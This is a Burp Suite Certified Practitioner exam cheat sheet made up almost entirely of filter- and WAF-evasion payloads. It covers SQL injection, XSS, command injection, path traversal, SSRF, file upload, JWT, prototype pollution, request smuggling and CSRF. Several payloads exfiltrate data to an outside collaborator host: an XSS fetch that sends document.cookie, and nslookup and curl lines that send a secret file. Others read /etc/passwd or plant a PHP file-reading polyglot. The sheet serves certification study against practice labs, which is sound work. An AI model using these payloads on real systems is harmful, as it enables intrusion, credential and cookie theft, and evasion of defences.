# WAF Bypass, Encoding & Obfuscation — BSCP Cheat Sheet

> PortSwigger states the exam *"requires you to be able to adapt your attack methods to bypass broken defenses — specifically, obfuscating attacks using encodings."* This file is the dedicated drill sheet for exactly that: how to re-encode/obfuscate a payload that got blocked or sanitized. Organized by technique and by context. Payloads are verbatim; swap in your own values.

---

## 0. The mindset (how to think when something is blocked)
1. **Find which layer blocks you.** Is it client-side JS validation, a server-side filter/WAF, or the parser itself? (Change `Content-Type`, resend in Repeater, drop the JS.)
2. **Find which layer decodes.** If the app URL-decodes once, double-encode. If it HTML-decodes before a JS/SQL parser runs, use HTML entities. The bypass lives in the gap between *what the filter sees* and *what the final interpreter executes*.
3. **One transform at a time**, then combine. Keep a known-good payload and only change the encoding.
4. **Context first** (HTML? attribute? JS string? URL? SQL? XML? OS shell?) — the right encoding depends entirely on context.

---

## 1. URL encoding (single & double)

| Char | Single `%` | Double `%25xx` |
|------|-----------|----------------|
| `'`  | `%27`     | `%2527`        |
| `"`  | `%22`     | `%2522`        |
| `/`  | `%2f`     | `%252f`        |
| `\`  | `%5c`     | `%255c`        |
| `<`  | `%3c`     | `%253c`        |
| `>`  | `%3e`     | `%253e`        |
| `.`  | `%2e`     | `%252e`        |
| `(`  | `%28`     | `%2528` (or `%25%32%38`) |
| `)`  | `%29`     | `%2529` (or `%25%32%39`) |
| NUL  | `%00`     | `%2500`        |

- **Single-decode server** → send `%27` and it becomes `'`.
- **Double-decode server** (decodes twice) → send `%2527` → `%27` → `'`. Classic in path-traversal "superfluous URL-decode" labs: `..%252f..%252f..%252fetc/passwd`.
- **Overlong/mixed**: `%25%32%38` decodes to `%28` then `(`.

---

## 2. HTML entity encoding
Use when input lands in HTML and is **HTML-decoded before** a JS/SQL/other parser runs.

- Named: `&quot;` `&apos;` `&lt;` `&gt;` `&amp;`
- Decimal: `&#39;` (`'`), `&#34;` (`"`), `&#60;` (`<`), `&#62;` (`>`)
- Hex: `&#x27;` (`'`), `&#x3c;` (`<`), `&#x53;` (`S`)
- No semicolon often still works: `&#39` / `&#x27`

Example (attribute/JS context): `&apos;` is HTML-decoded to `'` before an `onclick` handler's JS runs → breaks out even if literal `'` is filtered.

---

## 3. XML character references (great for XML-wrapped SQLi / WAF evasion)
When input is inside XML (e.g. a `storeId` element) the XML parser decodes entities **before** the value hits the SQL engine, so a keyword-based WAF never sees `UNION`/`SELECT`.

- Decimal: `&#85;` = `U`, `&#83;` = `S`
- Hex: `&#x55;` = `U`, `&#x53;` = `S`

Hackvertor (Burp) does this for you: select text → **Extensions ▸ Hackvertor ▸ Encode ▸ dec_entities / hex_entities**.
```
<storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities></storeId>
```
Manual form: `&#x55;NION &#x53;ELECT ...`

---

## 4. SQL injection WAF/filter bypass
- **Case variation:** `UnIoN SeLeCt`
- **Inline comments:** `UN/**/ION SE/**/LECT`, `/*!50000UNION*/`
- **Whitespace alternatives:** `/**/`, `%09` (tab), `%0a` (LF), `%0c`, `%0d`, `%a0`, parentheses `UNION(SELECT(...))`
- **Keyword-nesting** (filter strips once): `UNIOUNIONN SELESELECTCT`
- **String without quotes:** `CHR(65)` / `CHAR(65)`, or hex `0x61646d696e` (MySQL)
- **Concatenation:** Oracle/Postgres `'a'||'b'`, MySQL `CONCAT('a','b')`, MSSQL `'a'+'b'`
- **XML-entity encode** the whole payload (see §3) — the big one for the BSCP "filter bypass via XML encoding" lab.
- **Blind/time probes** per DB:
  - PostgreSQL: `'||pg_sleep(5)--`
  - MySQL: `' AND SLEEP(5)--`
  - MSSQL: `';WAITFOR DELAY '0:0:5'--`
  - Oracle: `' AND 1=(SELECT COUNT(*) FROM all_users t1,all_users t2,all_users t3)--`
- When you've located the param, let **sqlmap** handle tamper/encoding: `--level 5 --risk 3 --tamper=space2comment,charencode`.

Reference: [PortSwigger SQLi cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

---

## 5. XSS WAF/filter bypass (victim runs Chromium — pick Chrome-working vectors)
- **Polyglot** (fires in many contexts):
```
'"><script>{{7*7}}${7*7}$(alert(1)}"-prompt(1)-"fuzzer
```
- **Context break-outs:**
  - JS string: `'-alert(1)-'`  /  `\'-alert(1)//` (when `'` is backslash-escaped but `\` isn't)
  - Both quote+backslash escaped → break the block: `</script><script>alert(1)</script>`
  - Attribute: `"onmouseover="alert(1)` / `"><svg onload=alert(1)>`
  - `href`: `javascript:alert(1)`
- **Tag/case mangling** (filter strips first match): `<ScRiPt>...`, `<><img src=1 onerror=alert(1)>`, `<scr<script>ipt>`
- **No-parenthesis XSS:** `<svg onload=alert`1`>` (backtick call), `onerror=alert;throw 1`
- **No-dot property access:** `alert(document['cookie'])`, `self['alert'](self['document']['cookie'])`
- **String building / no literals:**
  - `eval('al'+'ert(1)')`
  - `eval(atob('YWxlcnQoMSk='))`  (base64 → `alert(1)`)
  - `String.fromCharCode(60,105,109,103,...)` to build `<img ...` without literals
- **Encoded parens in URL sink:** `%25%32%38` = `(`, `%25%32%39` = `)`
- **Blocked-tag/event brute force:** load PortSwigger's XSS cheat sheet into Intruder and fuzz tags then events. Working CSP-ish example:
```
<iframe src="...?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'>
```
- **AngularJS (sandbox escape):**
```
{{constructor.constructor('alert(1)')()}}
```
- **Exam reality:** `alert(1)` is only a probe — you must **exfiltrate the cookie**:
```
"-fetch('https://YOUR-COLLAB.oastify.com?c='+btoa(document.cookie))-"
```

Reference: [PortSwigger XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet).

---

## 6. OS command injection bypass
- **Separators:** `;` `|` `||` `&` `&&` `%0a` (newline) `$(...)` `` `...` ``
- **Space bypass (`IFS`):** `cat${IFS}/etc/passwd`, `{cat,/etc/passwd}`, `cat</etc/passwd`, `X=$'cat\x20/etc/passwd';$X`
- **Command-name obfuscation:** `ca''t`, `c"a"t`, `\c\a\t`, `/???/??t` (glob), `w'h'o'am'i`
- **Windows:** `c^a^t`, `wh"o"ami`
- **Base64 pipe:** `echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh`
- **OOB / blind exfil (exam-relevant, outbound restricted → DNS):**
```
x||nslookup+x.BURP-COLLABORATOR-SUBDOMAIN||
nslookup -q=cname $(cat /home/carlos/secret).BURP-COLLABORATOR-SUBDOMAIN
||curl https://YOUR-COLLAB.oastify.com/ -d @/home/carlos/secret||
```

---

## 7. Path / directory traversal bypass
- **Double URL-encode:** `..%252f..%252f..%252fetc/passwd`
- **Non-recursive filter (strips `../` once):** `....//....//....//etc/passwd`, `..././..././`
- **Absolute path** (when `../` stripped): `/etc/passwd`, or prefix the expected base: `/var/www/images/../../../etc/passwd`
- **Null byte (legacy PHP) for extension check:** `../../../etc/passwd%00.png`
- **Encode when "secret"/keyword blocked:** fully URL-encode the path, or `%2e%2e%2f`.
- Common read targets: `/etc/passwd`, `/etc/hostname`, `/home/carlos/secret`, `/proc/self/environ`, `.env`, `.bash_history`.

---

## 8. SSRF filter/blocklist bypass
- **Alternative loopback:** `http://127.1`, `http://0`, `http://[::1]`, `http://127.0.0.1.nip.io`
- **IP in other bases:** decimal `http://2130706433`, hex `http://0x7f000001` (or `0x7f.0x0.0x0.0x1`), octal `http://0177.0.0.1`, mixed `0177.0.0.0x1`
- **Case / trailing tricks:** `http://127.1/AdMiN/`
- **Parser confusion (whitelist bypass):** `http://expected-host@evil`, `http://evil#expected-host`, `http://expected-host.evil.com`, double-encoded `localhost:80%2523@`
- **Open-redirect chain** (filter blocks direct internal URL): point the SSRF param at an on-site open redirect, e.g. `path=http://192.168.0.12:8080/admin`.
- **Internal file read service (community note):** `http://localhost:6566/home/carlos/secret`.

---

## 9. File upload bypass
- **Extension blocklist:** `.phtml`, `.phar`, `.php5`, `.php3`, mixed case `.pHp`
- **Null byte:** `exploit.php%00.jpg`
- **Double extension / traversal in filename:** `exploit.php%00.jpg`, `..%2fexploit.php` (drop into an executable dir)
- **Content-Type spoof:** set `Content-Type: image/jpeg` on the PHP part
- **`.htaccess` trick** (Apache, maps a custom ext to PHP):
```
AddType application/x-httpd-php .l33t
```
then upload shell as `exploit.l33t`.
- **Polyglot (passes image validation):**
```
exiftool -Comment="<?php echo file_get_contents('/home/carlos/secret'); ?>" input.jpg -o polyglot.php
```

---

## 10. JWT bypass
- **`alg:none`** variants: `none`, `None`, `NONE`, `nOnE` (strip the signature).
- **Weak secret:** `hashcat -a 0 -m 16500 <jwt> rockyou.txt`.
- **RS256 → HS256 confusion:** grab the public key (`/jwks.json`, `/.well-known/jwks.json`), sign HS256 using the public key as the secret.
- **`jwk` header injection:** embed your own public key in the token header.
- **`kid` path traversal:** point `kid` at a predictable file, e.g. `../../../../../dev/null`, with symmetric key `k = AA==` (base64 of a null byte).

---

## 11. Prototype pollution filter bypass
- **Alternate keys:** `constructor.prototype` instead of `__proto__`.
- **Sanitizer that strips `__proto__` once (non-recursive):**
```
__pro__proto__to__       →  after one strip →  __proto__
```
- **Client-side source:** `?__proto__[transport_url]=data:,alert(1)` → bypass: `?__pro__proto__to__[transport_url]=data:,alert(1)`
- **Server-side JSON:** `"__proto__": { "isAdmin": true }`

---

## 12. HTTP request smuggling header obfuscation (TE)
Make the front-end ignore `Transfer-Encoding` while the back-end honors it (or vice-versa):
```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked        (space before colon)
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked  (leading space / folding)
Transfer-Encoding: chunked\r\nTransfer-encoding: cow   (duplicate)
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding:\x0bchunked      (vertical tab)
```
- Use **HTTP Request Smuggler**'s "Smuggle probe" / Labs tab; uncheck **"Update Content-Length"** in Repeater.
- Get the **hex chunk size** right for TE.CL, and remember the trailing `\r\n\r\n` after the final `0`.

---

## 13. CSRF / SameSite bypass
- **SameSite Lax via method override:** `/my-account/change-email?email=x@x.com&_method=POST`
- **SameSite Strict via on-site redirect/gadget:** `/post/comment/confirmation?postId=7../../../my-account/change-email?email=x@x.com%26submit=1`
- **Referer-contains check:** put target in your exploit URL query string + `Referrer-Policy: unsafe-url`:
```
history.pushState("", "", "/?YOUR-LAB-ID.web-security-academy.net")
```
- **Referer-present-only check:** drop Referer with `<meta name="referrer" content="no-referrer">`.
- **Token-in-cookie (duplicate):** inject a known `csrf` cookie via CRLF/`Set-Cookie` in search, then submit the matching value:
```
/?search=x%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None
```

---

## Sources
- [PortSwigger XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
- [PortSwigger SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [PortSwigger exam hints (obfuscation requirement)](https://portswigger.net/web-security/certification/exam-hints-and-guidance)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)
- [n0xturne/BSCP-Exam-Field-Guide](https://github.com/n0xturne/BSCP-Exam-Field-Guide)
- [DingyShark/BurpSuiteCertifiedPractitioner](https://github.com/DingyShark/BurpSuiteCertifiedPractitioner)
